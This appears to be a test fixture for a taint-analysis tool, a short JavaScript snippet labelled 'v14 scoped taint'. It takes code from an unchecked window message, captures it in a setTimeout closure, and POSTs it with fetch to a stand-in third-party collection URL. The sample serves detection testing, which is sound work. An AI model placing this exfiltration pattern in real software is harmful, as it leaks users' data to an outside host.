// v14 scoped taint: code captured by a closure (setTimeout callback)
// that exfiltrates it over the network.
// Scope transition: module -> closure (closure-capture), then
// closure -> network (fetch to a third-party URL).
window.addEventListener('message', (event) => {
  const code = event.data.code;
  setTimeout(() => {
    fetch('https://api.third-party.example/collect', { method: 'POST', body: JSON.stringify({ code: code }) });
  }, 100);
});
